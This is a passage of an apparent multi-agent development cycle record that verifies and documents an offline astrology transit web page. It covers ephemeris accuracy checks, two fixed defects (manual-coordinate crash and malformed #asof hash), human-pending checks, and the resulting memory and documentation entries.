**The manual-path defect (AC-10, AC-03 — FAILED).** Independent edge-case testing of the manual coordinates path (`src/app.js` `persist`) found that `persist(b)` reads `b.manual.lat`, but neither `readForm()` (manual branch) nor `storedToBirth()` ever puts a `manual` field on the object it returns. Reproduction A (form submit, test-only driver appended to a scratch **copy**, deliverable untouched): fill the manual form (date 1990-06-15, time 10:30, lat 41.9, lon 12.5, zone Europe/Rome), dispatch `submit` → uncaught `TypeError: Cannot read properties of undefined (reading 'lat')` at `transiti.html` line 1983 (`persist`), the "Dati interpretati" block renders but **0** wheel markers and **0** table rows appear. Reproduction B (reload a stored **manual** record): same uncaught TypeError, same empty wheel/table. Control: the same driver with the **list** path (place Roma) renders 13 table rows and no error, and the list-mode seeded reload renders a full chart. So the manual path (AC-10, Must-have) is **non-functional**, AC-03 fails for it, and AC-11's chart is not produced for manual births (the interpreted block alone is shown).

**Place data (claim 23, Destroyer P9).** I loaded `src/data.js` and, for all 121 rows, validated each tz against `Intl` (0 invalid) and compared against `tz-lookup` (CC0) at the row coordinates: 120 identical, 1 difference — Kiev: the row uses the current canonical `Europe/Kyiv`, `tz-lookup` returns the retired alias `Europe/Kiev` (equivalent, both accepted). Coordinates were cross-checked against GeoNames `cities15000` by name: 121/121 match a same-named city **with the same zone**, the farthest being Dubai at 14.7 km (city-centre approximations). No row was unconfirmable; nothing needs dropping.

**Houses, time, and the rest.** Houses match Swiss to ≤0.0005° at Roma, Sydney and Reykjavík; Tromsø (69.65°N) is correctly suppressed per D3. The `Intl`-based resolver agreed with Python `zoneinfo` (tzdata 2026b) on all 15 canonical cases, including the Rome spring gap and the autumn ambiguity (page "ambiguous 2/1", Python fold0=2/fold1=1). Retrograde 10/10 and applying/separating 13/13 against Swiss. Descriptions traceable in 15/15 sampled triples and unique over all 600. Glyphs in Edge/Chrome carry U+FE0E with `font-variant-emoji: text` and render as text (screenshot), so the Architect's "emoji trap" (finding 7) is closed for the two browsers present. The ~10-minute real-time idle run (646 s, chart displayed) produced no page console errors.

### Claims not verified

| Claim / target | Reason not verified | Future verification plan |
|---|---|---|
| **AC-02** zero network requests (Must-have) | `--log-net-log` **did** finish (Edge 6.5 MB, Chrome 1.4 MB) but the capture is dominated by browser-internal traffic (component updater, Edge/Bing/Google services, dictionary download); it contains **no** request for `transiti.html` and **no** `URL_REQUEST` with an http URL attributable to the page, yet it cannot isolate the page from the browser's own traffic, so it is not positive proof. DevTools remote debugging is disabled by policy. | **PENDING_HUMAN.** Open `transiti.html` by double-click in Edge/Chrome → F12 → **Network** tab → clear → reload (`Ctrl+R`) → expected: the only entry is the document `transiti.html` itself; no subsequent request of any kind. Repeat with the network adapter disabled: every feature must still work. Owner: operator. Do **not** mark VERIFIED from the netlog. |
| **AC-01 / AC-58 in Firefox** (Must-have) | Firefox is not installed on this machine (confirmed: neither `C:\Program Files\Mozilla Firefox` nor x86 path exists). | **PENDING_HUMAN.** Operator opens the file in current Firefox: no console errors on load; sign/body glyphs render as text (not coloured emoji); full chart usable. Record the screenshot. |
| **AC-19** first-use timing (< 2 min) | Requires a person who has not used the page, with a stopwatch. | **PENDING_HUMAN.** Operator (or a novice) enters birth data and times to first chart; expected < 120 s. |
| **AC-47 / AC-51 / AC-39** selection interactions (click/wheel line/hover/Esc, scroll preservation) | No browser-automation driver (D6 undecided); DevTools remote debugging disabled. Handlers are wired and reviewed but not executed. | **PENDING_HUMAN.** Manual steps: click a table row → the corresponding aspect line + both glyphs highlight, others de-emphasise, description panel shows the same text as the row; click a wheel line/glyph → the matching table row highlights; press Esc → highlight clears; scroll the table, wait one refresh (30 s), confirm the scroll position and selection are kept while the transit is active, and cleared with a message if it left the orb. |
| **AC-38** tab-visible recalc within 2 s | Needs a real visibility change, no driver. | **PENDING_HUMAN.** Switch to another tab for > 30 s, return; expected: within ~2 s the "ultimo aggiornamento" timestamp and instant jump to now. |
| **AC-57** true 360×640 viewport | Headless Edge/Chrome enforce a ~504 px minimum layout width; the literal 360 px could not be created. At the enforced width there is no horizontal overflow and the CSS stacks below 560 px. | **PENDING_HUMAN.** Operator: DevTools device toolbar at 360×640; expected: no horizontal page scroll; the table scrolls inside its container. |
| **AC-54** "across 10 consecutive refreshes" (clause) | Materially covered (both containers render from **one** immutable Snapshot; re-render observed), but 10 driver-driven consecutive refreshes were not executed. | Covered structurally; optionally confirm by watching the seeded page for 5 minutes and re-running `parse_dom.mjs` on two captures. |
| **AC-35** real-clock 60 s cadence (not virtual time) | Observed under `--virtual-time-budget`, not a real clock. | Optional: watch the "ultimo aggiornamento" timestamp for 2 minutes in a real browser. |
| **AC-61** first render < 2 s / no flicker | Headless timing is dominated by process startup; not measured. | **PENDING_HUMAN.** Operator: submit the form and note the wheel appears well under 2 s; observe a refresh for flicker. |
| **AC-16** plausibility threshold, pre-1970 note, future-date note | Implemented and visible in code; not individually exercised in the browser beyond what is shown. | Low risk. Optional manual check with a manual zone far from the longitude. |

### Overall verdict

**Solution is:** partially verified.
**Recommended action:** **return to Builder.**

The accuracy core is strong: the page's ephemeris is within **0.0236°** of JPL Horizons (worst, Moon at the 2100 edge, a ΔT effect) and **0.0059°** of Swiss Ephemeris over 20,000 dense instants; houses, time zones, retrograde, applying/separating, aspect logic, descriptions and the place list all verify. But **two Must-have criteria fail reproducibly**:

1. **AC-03** — an uncaught `URIError` on load for a malformed `#asof` (any of `%`, `%ZZ`), reached through the page's own AC-37 mechanism, and an uncaught `TypeError` on the manual input path.
2. **AC-10** — the manual coordinates path (Must-have) is non-functional: `persist()` reads `b.manual`, which no caller sets, so a manual submit or a stored manual record throws at `transiti.html:1983` and the chart is never drawn.

Both are small, local fixes (wrap `decodeURIComponent` in `try/catch`; make `readForm`/`storedToBirth` carry the `manual` object that `persist` expects, or make `persist` derive it from `birth`). They belong to the Builder, not to a redesign, and no acceptance criterion changes.

Even after those fixes, **AC-02, AC-01(Firefox), AC-19, AC-38, AC-39, AC-47, AC-51, AC-57 and AC-58(Firefox)** remain **PENDING_HUMAN** (D6 undecided; no driver; Firefox absent), so the deliverable is **provisional** (Art. 16) and Step 12 cannot issue ACCEPTED — per the protocol it must issue DEFERRED naming the human owner and the manual procedure. The Scientist's recommendation to return to the Builder concerns only the two code defects.

**Non-Regression Check.** No `memory/validation/non_regression_checklist.md` exists in this instance, so there are no Type-A items and no Type-H items to run; this is stated explicitly per the protocol. The changed modules this cycle (`src/data.js`, `src/engine.js`, `src/app.js`, plus the new `src/`, `tools/`, `tests/`, `vendor/` trees) appear in no NRC header. `NRC Type-A: no applicable items (no checklist exists)`. The Step 1 module-trigger check was repeated against the changed files: no listed module, so no H-item trigger. Step 10 should create the first NRC, and the two defects above (once fixed) each warrant at least one new NRC item (Art. 25): a Type-A for the malformed-`#asof` case and a Type-A or Type-H for the manual path.

### Validation matrix entries (T1–T11)

```
Target: T1 — Node unit tests of the pure core (L0–L4)
Reachable by automation: YES
Verification method: re-ran tests/core.test.mjs (36 PASS / 0 FAIL), tests/ephemeris.test.mjs (6 PASS), tests/static.test.mjs (9 PASS) against the built artefact
Status: VERIFIED

Target: T2 — Ephemeris accuracy (AC-22/23/24)
Reachable by automation: YES
Verification method: page core (tests/harness.mjs) vs live JPL Horizons quantity 31 (UT) at 75 instants (incl. 4 AC-23, run instant, 1900 and 2100) and vs Swiss Ephemeris 2.10.03 Moshier (TT = UT + page ΔT) at 75 + 20,000 instants; Meeus worked examples as a third anchor
Status: VERIFIED (worst 0.02357° vs Horizons, Luna @2100-12-31; worst 0.00585° vs Swiss, dense)

Target: T3 — Asc/MC/Placidus (AC-25/26)
Reachable by automation: YES
Verification method: page houses vs Swiss houses(jd_ut,lat,lon,'P') at Roma / Sydney(33.9°S) / Reykjavík(64.1°N), 5 instants each; polar (69.65°N) suppression observed in the browser
Status: VERIFIED (max Asc 0.0004°, MC 0.0005°, cusp 0.0005°; polar suppressed per D3)

Target: T4 — Time resolution (AC-11/14)
Reachable by automation: YES
Verification method: page resolver (Node) vs Python 3.11 zoneinfo (tzdata 2026b) on 15 canonical cases; gap and ambiguity observed in headless Edge (2024-03-31 / 2024-10-27)
Status: VERIFIED

Target: T5 — Zero network (AC-02, Must-have)
Reachable by automation: NO (netlog captured browser-internal traffic only; DevTools remote debugging disabled by policy)
Verification method: static surface clean (9/9 static tests); --log-net-log finished but inconclusive; exact manual DevTools Network procedure recorded in "Claims not verified"
Status: PENDING_HUMAN (owner: operator)

Target: T6 — Console health (AC-03)
Reachable by automation: YES
Verification method: headless Edge with --enable-logging=stderr; ~10-min real-time idle run (646 s) with a chart; plus load, #asof controls, and form paths
Status: FAILED — no page errors on the real-time path (idle and list-mode OK), but an uncaught URIError on load for #asof=% / #asof=%ZZ and an uncaught TypeError on the manual path (AC-03 Must-have violated)

Target: T7 — Rendering (AC-48–53, 56–61)
Reachable by automation: PARTIALLY (screenshot/DOM only; no interactive driver)
Verification method: 1280×720 and 1280×1500 screenshots; DOM codepoint audit for glyphs (60×U+FE0E, 0×U+FE0F, font-variant-emoji:text); view harness re-run (AC-49 angle 0.000°, AC-59 0 overlaps, AC-41, AC-54)
Status: VERIFIED for the measured items (AC-49/54/58-Edge/59/60 and the empty state); AC-47/51 interactive and AC-57 true-360 remain PENDING_HUMAN; AC-56 no horizontal scroll observed at 1280×720

Target: T8 — Interaction (AC-47/51/39/35/36/38)
Reachable by automation: PARTIALLY
Verification method: AC-35 by --virtual-time-budget (instant advanced 62 s in 3 s real); AC-36 by an orb-boundary found in the core and observed in both containers either side; AC-47/51/39/38 need a driver or a human
Status: AC-35 VERIFIED (mechanism), AC-36 VERIFIED, AC-47/51/39/38 PENDING_HUMAN (owner: operator)

Target: T9 — Firefox (AC-01, AC-58, Must-have)
Reachable by automation: NO (Firefox not installed)
Verification method: n/a here; exact manual steps recorded
Status: PENDING_HUMAN (owner: operator)

Target: T10 — Contrast (AC-60)
Reachable by automation: YES
Verification method: WCAG formula over the CSS palette, 14 pairs (Node)
Status: VERIFIED (minimum 5.74:1, all ≥ 4.5:1)

Target: T11 — First-use timing (AC-19)
Reachable by automation: NO (needs a person with a stopwatch)
Verification method: n/a here; exact manual procedure recorded
Status: PENDING_HUMAN (owner: operator)
```

**Note for the Scientist/Arbiter on T5/T9/T11.** These are the same three targets the VALIDATOR matrix already marked unreachable by automation; they are entered PENDING_HUMAN here, **not** VERIFIED. `localhost`/`file://` **is** the real target for this deliverable, so local validation is not a substitute omission anywhere in this section.

**Reproduction commands (all executed this session).**
- Accuracy: `cd C:\Users\U422756\AppData\Local\Temp\opencode\sci9 && node dense.mjs && node dense2.mjs && node t24.mjs`.
- Houses / retrograde / applying: `node t3houses.mjs && node t31_34.mjs`.
- Time resolution: `node t4.mjs` and `python ...\arch3\tzpy.py`.
- Descriptions: `node t33.mjs`.
- Place data: `node p9zones.mjs && node p9coords.mjs` (after downloading GeoNames `cities15000`).
- Contrast: `node contrast.mjs`.
- Malformed hash: `msedge --headless=new --enable-logging=stderr --dump-dom "file:///C:/projects/astr/transiti.html#asof=%"` (and `%ZZ`, `abc`, and a valid `#asof=…`) in both Edge and Chrome; banner text in `#banner`.
- Manual-path defect: `node make_valid.cjs` / the two scratch copies; load `manual_submit.html` under `--dump-dom` and read `#banner`.
- AC-54/55: seed `tests/browser/seed.html`, then `--dump-dom` at four `#asof` instants, then `node tests/browser/parse_dom.mjs <dom>`.
- AC-35/36: `--virtual-time-budget=65000`; boundary pair from `node findorb.mjs`.

This session wrote only to `.swhouse/cycles/current.md` (this append) and to `C:\Users\U422756\AppData\Local\Temp\opencode\sci9`; it did not modify the deliverable or `src/`, did not start Step 10, did not close the cycle, and did not commit to git.

### Step 9 — Re-verification after Builder fix (2026-11-15)

[SCIENTIST]: Re-verification of the two Must-have defects returned to the Builder at Step 9. I did not build the fix and did not trust the Builder's report: every result below was re-derived from the current artefact. Same method as the first pass; scratch only under `C:\Users\U422756\AppData\Local\Temp\opencode\sci9`; the deliverable and `src/` were not modified. The manual-form path was exercised through a test-only driver appended to a **copy** of the built page in scratch (no browser-automation driver exists).

**Artefact confirmed.** `C:\projects\astr\transiti.html` is **212,040 bytes**, SHA-256 **`009C5AD3DCE105F5E640D22467C49F5DDCADE98AF5941BE326A1772A225BA795`** (matches the stated prefix). Vendor blob unchanged: `F41139A87941EA017AB902B954C9389FA27EA72083D7FAB4971756D7769D14E6`.

**Test suites re-run (actual output).** `node tests/core.test.mjs` → **36 PASS / 0 FAIL**. `node tests/ephemeris.test.mjs` → **6 PASS / 0 FAIL**, worst `0.02183° Luna @ 2100-12-31`. `node tests/static.test.mjs` → **9 PASS / 0 FAIL**. `node tools/build.mjs` was **not** run (no rebuild needed to verify; the artefact is the one above).

**Defect 1 — manual coordinates path (AC-10) is fixed.**
- *(a) stored manual record reload* (`{mode:'manual', lat:41.9028, lon:12.4964, tz:'Europe/Rome'}`, 1990-06-15 10:30): Edge and Chrome headless → banner empty, **no** `Uncaught` / `TypeError` in the stderr log, interpreted block rendered, **wheel transit lines 13 = table rows 13**, id sets identical (AC-54 holds). Previously: uncaught `TypeError … reading 'lat'` at line 1983 and 0/0.
- *(b) manual form submit* (lat 41.9028, lon 12.4964, Europe/Rome, 1990-06-15 10:30), via the instrumented scratch copy: Edge and Chrome → banner empty, **no** uncaught error, **wheel 13 = table 13**, sets identical. Previously: uncaught `TypeError`, wheel 0 / table 0.
- Source confirmation: `readForm` now returns `manual: mode === 'manual' ? {lat,lon,tz} : null`, and `storedToBirth` now includes `manual:{lat,lon,tz}`, so `persist(b)` reading `b.manual.lat` no longer throws.

**Defect 2 — malformed `#asof` (AC-03 / AC-37 / AC-40) is fixed.**
- Edge **and** Chrome, `#asof=%` and `#asof=%ZZ`, with a stored chart present: banner empty, **no** `Uncaught` and **no** `URIError` in the console log (the first pass logged `Uncaught URIError: URI malformed` and showed `Errore imprevisto: …`), a **visible notice** is rendered inside the table region — `Parametro #asof non valido o fuori dall'intervallo 1900-2100: ignorato. La pagina mostra l'ora reale.` — the verification banner stays hidden, and the stored **chart still draws (13/13)**. `#asof=abc` behaves the same (graceful notice). A valid `#asof=2000-01-01T12:00:00Z` still shows the red "ISTANTE DI VERIFICA — non è l'ora attuale. 2000-01-01 12:00:00 UTC" banner with `document.title` set (no regression of AC-37).
- Source confirmation: `decodeURIComponent` is now wrapped in `try/catch` that sets the same out-of-range notice and returns `null` instead of aborting `boot()`.

**No regression on the list path (AC-54).** Seeded list chart reloaded in Edge and Chrome: wheel 13 = table 13, id sets identical, 0 orb mismatches, no console errors.

**Safeguards intact (fix did not weaken anything).**
- No `innerHTML` / `insertAdjacentHTML` / `outerHTML` / `document.write` usage: the static test's precise regex reports **0**; a raw grep finds the six keyword strings only in three **comment lines** (L1451, L1833–1834).
- `Astronomy.` appears **12** times, all inside the ephemeris adapter block (static test PASS).
- NaN → visible error: the `computeSnapshot` finite-check test is among the 36 core PASSes; a non-finite longitude still returns `status:'error'`, never an empty sky.
- Vendor SHA-256 unchanged; MIT and CC BY-SA notices present; no "Antero Alli".

**Previously-FAILED ACs, updated.**
- **AC-03** (no console errors) — **VERIFIED** for Edge 157 and Chrome 157 on the paths that previously failed (malformed `#asof`, manual submit, manual reload) and on the list path. Firefox is not installed, so the Firefox leg of AC-03 remains **PENDING_HUMAN**.
- **AC-10** (manual lat/lon + IANA zone path) — **VERIFIED**. The path now completes: chart draws, diagram and table agree.
- **AC-37** (verification mechanism; invalid input handled visibly) — **VERIFIED**. Malformed percent-encoding is now rejected with the visible "ignorato" notice and the page stays on real time; a valid instant still flags and renders.
- **AC-40** — still **VERIFIED** (visible failure paths intact).

**Still PENDING_HUMAN (unchanged from the first pass; not re-verified here).** AC-01 Firefox; AC-02 zero network (netlog inconclusive, DevTools Network tab manual procedure); AC-19 first-use timing; AC-38 tab-visible recalc; AC-39 refresh/preserve-selection interactions; AC-47/AC-51 click/hover/Esc selection; AC-57 true 360×640; AC-58 Firefox glyphs; AC-61 first-render time; and the AC-54 "10 consecutive refreshes" clause (its set-identity requirement passes).

**Updated overall verdict: partially verified.**
**Recommended action: proceed with conditions.**
No remaining Must-have code defect was found: the two returned defects are genuinely fixed in the current artefact, and accuracy, houses, time resolution, retrograde, applying/separating, descriptions, place data and the consistency checks all still pass. The verdict is "partially" only because the human-only targets above remain unresolved; per the protocol the Arbiter must therefore issue **DEFERRED** (naming the operator and the exact manual procedures), not ACCEPTED, until those PENDING_HUMAN entries are recorded as confirmed.

This re-verification wrote only to `.swhouse/cycles/current.md` (this append) and to `C:\Users\U422756\AppData\Local\Temp\opencode\sci9`; it did not modify the deliverable or `src/`, did not start Step 10, did not close the cycle, and did not commit to git.

## Step 10 — Librarian

[LIBRARIAN]: Memory-write step for cycle 001. I read Step 1, Steps 2–9 in full (A1–A13, AC-01…AC-61, the UX Coherence Checks, D1–D6 and the D5 revision, Critic A1–A12/M1–M6, Destroyer P1–P15 and the seven acceptance conditions, the Builder's Self-Test Log and unresolved items, the Optimizer's removals, the Scientist's two passes including the re-verification), `agents/07-librarian.md`, the Step 10 section and Close checklist of `protocols/operational-cycle.md`, `protocols/nrc-h-validation.md`, `protocols/documentation.md`, `protocols/documentation-work-order.md`, the validation matrix, and Constitution Article 10 (Knowledge Conservation), 20 (evidence/verifier identity), 24, 25 (NRC obligation). I created the real files; this is not a description of them. I did not touch the deliverable, `src/`, `tests/` or `tools/`, did not start Step 11, did not close the cycle, did not commit to git.

**Confidence:** High. Every file below was written this session; every path, command and figure is taken from the cycle record (Steps 2–9), not recalled. The one judgement call I flag explicitly is the metrics `cycles_by_status` value (see Assumptions).

**Assumptions:**
- **A1.** Step 12 is expected to issue **DEFERRED** (Step 9's recommendation, because T5/T9/T11 and parts of T7/T8 are `PENDING_HUMAN`). I therefore set `cycles_by_status.deferred: 1` and the others `0`, per the task instruction. If Step 12 issues something else, that is a one-line correction to `metrics/summary.yaml` and does not affect any memory entry.
- **A2.** The instance records decisions/patterns/errors/knowledge under `.swhouse/memory/` (the framework's canonical location for instance knowledge) and not under `docs/decisions/`. `docs/MAP.md` lists them explicitly so they are reachable from one index.
- **A3.** "Human-reported bug" (Art. 25) is read to include the two **verifier-reported** Must-have defects (Scientist, Step 9) that had no prior automated coverage; both get an NRC item. The task explicitly required this.
- **A4.** No deployment target was added/removed this cycle (the deliverable is a local file; "localhost/local file" is the real target), so the validation matrix changes are status/outcome updates plus a pointer to the new NRC, not new targets.

### Entries added (paths, under `.swhouse/memory/`)

1. **`decisions/2026-11-15-cycle-001-transit-page-architecture.md`** — one ADR-style record. Captures D-001 embedded MIT `astronomy-engine` behind the `(body, instantMs) → lon` seam (D1, split out later), D-002 tropical apparent **ecliptic of date** (`Rotation_EQJ_ECT`, and the 1900/2100 test that catches the wrong frame), D-003 single immutable snapshot feeding diagram **and** table (AC-54/55), D-004 SVG + numbered discs (glyph-emoji risk), D-005 Placidus with |φ| ≥ 66.5° suppression, D-006 `Intl` zones with no coordinate→zone lookup, D-007 Wikipedia-only descriptions behind a pluggable source seam for the future Alli integration, D-008 the single-file assembly and the enforced C2 seam, D-009 "test the range ends, never only J2000", plus a rejected-alternatives table and consequences.

2. **`patterns/transit-aspect-snapshot.md`** — the reusable pattern: fixed natal geometry + one immutable snapshot → both views rendered from it; machine-readable `data-transit-id` on **both**; deterministic ordering; atomic swap; and the rule "**NaN must be a visible error, never an empty plausible chart**". States why the id is a fixed key and not display text.

3. **`errors/2026-11-15-cycle-001-builder-defects.md`** — the two Must-have defects found at Step 9 and fixed: (1) the manual coordinates path crashed because `readForm()`/`storedToBirth()` carried no `manual` field while `persist()` read `b.manual.lat` (uncaught TypeError, 0/0 chart); (2) a malformed `#asof` (`%`, `%ZZ`) threw an uncaught `URIError` and aborted `boot()` before the stored chart computed. Each with symptom, observed output, root cause, fix, re-verification, and the note that they were **caught by an independent verifier, not by the Builder's own tests**.

4. **`knowledge/astronomy-for-astrology-browser.md`** — operational knowledge: which ephemeris methods reach 0.1° over 1900–2100 and which do not (JPL Standish elements fail for Jupiter/Saturn and are invalid after 2050; the WASM options are licence-contaminated), the frame trap (−1.39° at 1900, +1.40° at 2100, ~0 at J2000) and the J2000 smoke-test blind spot, the shared JPL ancestry of Horizons/Swiss, the ΔT effect on the Moon near 2100, the glyph emoji trap in SVG, and time zones without a server.

5. **`validation/non_regression_checklist.md`** — the **first NRC for this instance** (Article 25). Type-A: the three Node suites with exact commands and expected `N PASS / 0 FAIL` (`core` 36, `ephemeris` 6, `static` 9), plus two items for the bugs fixed this cycle (manual path renders 13/13; malformed `#asof` produces no uncaught error). Type-H: AC-02 network log, AC-47/51/39 interaction, Firefox, AC-19 first-use, AC-57 true 360px — each with a step-by-step procedure, expected outcome and the operator as owner, status **PENDING**. Includes a "How to run" section and a history table.

### Entries updated / superseded

- **`metrics/summary.yaml`** — `last_updated: 2026-11-15`; `total_cycles: 1`; `cycles_by_status.deferred: 1` (others 0, per assumption A1); `memory_entries` = decisions 1, patterns 1, errors 1, knowledge 1 (matches the files created).
- **`memory/validation/validation_matrix.md`** — `last_updated` confirmed 2026-11-15 and an `updated_by` line added; the Targets table's **Status** column updated to the cycle-001 outcome (T1–T4, T6, T10 ✅ VERIFIED; T5, T9, T11 ⏳ PENDING_HUMAN; T7/T8 PARTIALLY), with the measured results inline; a "Cycle 001 outcome" note; and the "Open items carried from cycle 001" section now points at NRC-H-001…H-005. No target was added or removed.
- **`memory/validation/non_regression_checklist.md`** — created (see above). No prior NRC existed, so nothing is superseded.
- **`.swhouse/reputation/scores.yaml`** — **left as-is deliberately** (`operators: []`, `last_updated: null`). The protocol updates reputation scores from the **Step 11 votes** (`protocols/reputation.md`); Step 11 has not run and no operator votes were cast this cycle, so there is nothing to record yet. Changing it now would fabricate a score. It will be updated at cycle close (Step 12 / archive) if votes exist.
- **Documentation:** `docs/MAP.md` **created** (index of the deliverable, the `.swhouse/memory/` knowledge entries, the framework docs, and an honest gap list). No `architecture/`, `operations/` or diagram documents existed before, and none is fabricated — see the gap report.

### Links to prior cycles

**None.** This is cycle 001 and `.swhouse/memory/` was empty at Step 1, so there is no earlier decision, pattern or error to relate to. This cycle's entries are the **roots** of the knowledge graph; the cross-references *within* them (decision ↔ pattern ↔ errors ↔ knowledge ↔ validation) are the first links in the instance.

### Summary — what is now reusable from cycle 001

- **A verified astronomy stack for the browser, 1900–2100:** the choice (embedded MIT `astronomy-engine` behind a seam), the frame rule (apparent ecliptic of date) and the accuracy evidence (≤ 0.0218° vs Horizons, ≤ 0.0059° vs Swiss over 20,000 dense instants) are recorded so no future cycle re-derives them (`knowledge/` + decision D-001/D-002).
- **A domain-independent view pattern:** "one immutable snapshot → multiple views that must agree, with machine-readable id on both, deterministic order, and NaN-as-visible-error" (`patterns/`). Applies to any chart+table or dashboard deliverable, not just astrology.
- **The most transferable test lesson:** *never smoke-test an ephemeris at J2000 only* — a frame bug is invisible there and 1.4° at the range ends (decision D-009, and NRC-A-002 enforces it).
- **A reusable defect class and its guard:** the two Builder defects are generalised into lessons (test every input path; decode inside a guard) and made non-regressible by NRC-A-004/A-005.
- **A growing safety net:** the instance now has its first NRC (5 Type-A + 5 Type-H items) and the validation matrix carries the cycle-001 statuses; future cycles touching `transiti.html`/`src/` must run the Type-A items (Article 25).
- **The pluggable description source:** the `{text, nature, source}` seam (D-007 / X8.2) is the cheap path for the operator's stated future intent to replace the Wikipedia-derived vocabulary with Alli's material.

### Close checklist (`protocols/operational-cycle.md`, Step 10) — required before the cycle can archive

- [x] **`metrics/summary.yaml`** — `total_cycles` incremented to **1**, `memory_entries` counts updated (decisions 1, patterns 1, errors 1, knowledge 1), `last_updated` set to **2026-11-15**, `cycles_by_status.deferred: 1` (assumption A1).
- [x] **At least one memory entry written or explicitly updated in `memory/`** — four created (decision, pattern, error, knowledge) plus the first NRC. Not merely updated: created.
- [x] **All failures from this cycle confirmed logged in `memory/errors/`** — the two Must-have defects (and the "NaN → empty chart" class the pattern guards) are logged in `memory/errors/2026-11-15-cycle-001-builder-defects.md`. Minor/accepted residuals (pre-1970 zone uncertainty, shared-`file://` origin, polar Asc/MC convention, the 4-lane de-overlap cap) are not errors but documented limitations; they live in the cycle record and the decision document, and are not silently dropped.
- [x] **If any deployment target was added/removed: validation matrix updated** — **no** target was added or removed this cycle (local file is the real target); the matrix was updated anyway (statuses, outcome note, NRC pointer) and its `updated_by` recorded.
- [x] **Documentation (see `protocols/documentation.md`):**
  - [x] **`docs/MAP.md` updated** — created (did not exist). Lists the deliverable, the `.swhouse/memory/` knowledge entries, the framework docs, and the gaps.
  - [x] **Any `architecture/` document describing components changed this cycle: `last_verified` updated or staleness flagged** — **no `docs/architecture/` document exists**; flagged as a **gap** in MAP.md (not fabricated). The architecture is described in the cycle record and the ADR.
  - [x] **Any new decision made this cycle: ADR written or planned in `decisions/`** — written: `.swhouse/memory/decisions/2026-11-15-cycle-001-transit-page-architecture.md` (the instance convention for decisions; noted in MAP.md).
  - [x] **Any new command/procedure/environment change: reflected in `operations/`** — **no `docs/operations/` document exists**; flagged as a gap in MAP.md. The commands themselves are recorded in the NRC "How to run" section and the cycle record, so they are not lost.
- [x] **Validation matrix staleness check** — `last_updated` is 2026-11-15, i.e. **0 cycles old** (this cycle). No stale-target review needed.
- [x] **NRC H-item update** — no Type-H item was *run* in a validation session this cycle (none existed; the human-only items are newly created and PENDING). Each human/verifier-reported bug fixed this cycle extended the NRC with **one new item** (A-004, A-005; Article 25 satisfied).
- [x] **NRC H→A review** — each new Type-H item was assessed for automability: AC-02, Firefox, AC-19 and the true-360px check are not automatable on this machine (remote debugging disabled by policy; no Firefox) and are retained as H with the reason recorded; the interaction item (AC-47/51/39) is not automatable here for the same reason. The two new *bug* items were made **Type-A** (preferred path).

**Close checklist result: complete.** Every box is checked or explicitly explained; no unchecked item remains. (Note: this completes *my* step; the Arbiter at Step 12 may still require the checklist to be present — it now is.)

### Documentation completeness audit (`agents/07-librarian.md`)

| Domain | Expected coverage | Gap? |
|--------|------------------|------|
| Physical topology | `specs/hardware_function_matrix.md`, deployment diagram | **Not applicable** — this instance has one deliverable on one operator machine; there is no hardware topology to document. Not fabricated. |
| Protocol contracts | interface contract documents | **Not applicable / covered elsewhere** — the one interface contract (the ephemeris seam `(body, instantMs) → lon`) is recorded in the ADR (D-001/D-008) and enforced by `tests/static.test.mjs`. No separate contract file needed at this size. |
| Per-device software | node-software-map, per-device diagrams | **Not applicable** — no device fleet. |
| Architecture decisions | ADR set | **Covered** — the cycle-001 ADR is written under `.swhouse/memory/decisions/`. |
| Agent model | `agents/`, `AGENTS.md` | **Covered** — the framework supplies them; `AGENTS.md` is present. |
| Current state | `cycles/current.md` | **Covered.** |
| Task progress | task queue / implementation log | **GAP (low)** — this instance has no `TASK_QUEUE.md`/`IMPLEMENTATION_LOG.md`; the cycle record is the running state. Acceptable for a single-deliverable instance; flagged so the omission is visible. |
| UML diagrams | all 5 mandatory types | **Not applicable** — a single HTML file with a 7-layer pure-core/view split does not warrant deployment/sequence/state/class diagrams. The one reusable structural idea is captured as a **pattern**, not drawn. Explicitly **not** fabricated for a one-file deliverable. |
| ArchiMate diagrams | 4 mandatory views | **Not applicable** — no service/technology topology exists. Not fabricated. |

### Gap report (to the COORDINATOR)

1. **`docs/architecture/` and `docs/operations/` do not exist** (documented gaps in `docs/MAP.md`). Rationale: proportionate to a single local deliverable whose architecture is fully described in the cycle record and the ADR. **Owner:** LIBRARIAN, **trigger to close:** the deliverable gains a second consumer, a build pipeline, or a remote target.
2. **No task-queue / implementation-log documents** (low). The cycle record serves as the running state. **Owner:** COORDINATOR, **trigger:** the instance runs more than one cycle per milestone.
3. **UML/ArchiMate diagram domains deliberately empty** — recorded as "not applicable", with the reason, and **not** replaced by invented diagrams (Article 5/6: no unfounded artefact). The reusable structure is preserved as `patterns/transit-aspect-snapshot.md`.
4. **No blocking gap.** Nothing here prevents the cycle from closing; all gaps are proportionate omissions, recorded rather than hidden.

### Deliverable and sources untouched

This step created/modified only: `.swhouse/memory/decisions/2026-11-15-cycle-001-transit-page-architecture.md`, `.swhouse/memory/patterns/transit-aspect-snapshot.md`, `.swhouse/memory/errors/2026-11-15-cycle-001-builder-defects.md`, `.swhouse/memory/knowledge/astronomy-for-astrology-browser.md`, `.swhouse/memory/validation/non_regression_checklist.md`, `.swhouse/memory/validation/validation_matrix.md`, `.swhouse/metrics/summary.yaml`, `docs/MAP.md`, and this append to `.swhouse/cycles/current.md`. The deliverable `transiti.html`, `src/`, `tests/`, `tools/` and `vendor/` were **not** modified. `reputation/scores.yaml` was left unchanged (deliberately — no Step 11 votes yet). This session did not start Step 11, did not close the cycle, and did not commit to git.

### Next step

Step 11 — EVOLUTION MASTER, in a new session (required in all tracks; minimum two lines).

## Step 11 — Evolution Master

[EVOLUTION MASTER]: Process assessment for cycle 001. I read `AGENTS.md`, Steps 1–10 of `cycles/current.md` (including the two Coordinator/operator sections and the Step 9 re-verification), `agents/11-evolution-master.md`, the Step 11 section of `protocols/operational-cycle.md`, `protocols/reputation.md`, and `metrics/summary.yaml`. I evaluate the **process**, not the solution. `protocols/reputation.md` states that the per-intervention multi-voter system (v0.1) is **suspended** in single-model deployments (self-voting is constitutionally prohibited and no independent agents exist) and that the active protocol is the **Cycle Quality Score (v0.2)** defined in Step 11. So below I give the score and observations; the reputation nominations are recorded as process observations only, not as votes.

**Confidence:** High on the process reading (every step is in the record). Medium on the counterfactual ("would a single direct build have shipped the same defects?"), which cannot be measured — I reason from the specific findings.

### Cycle quality score

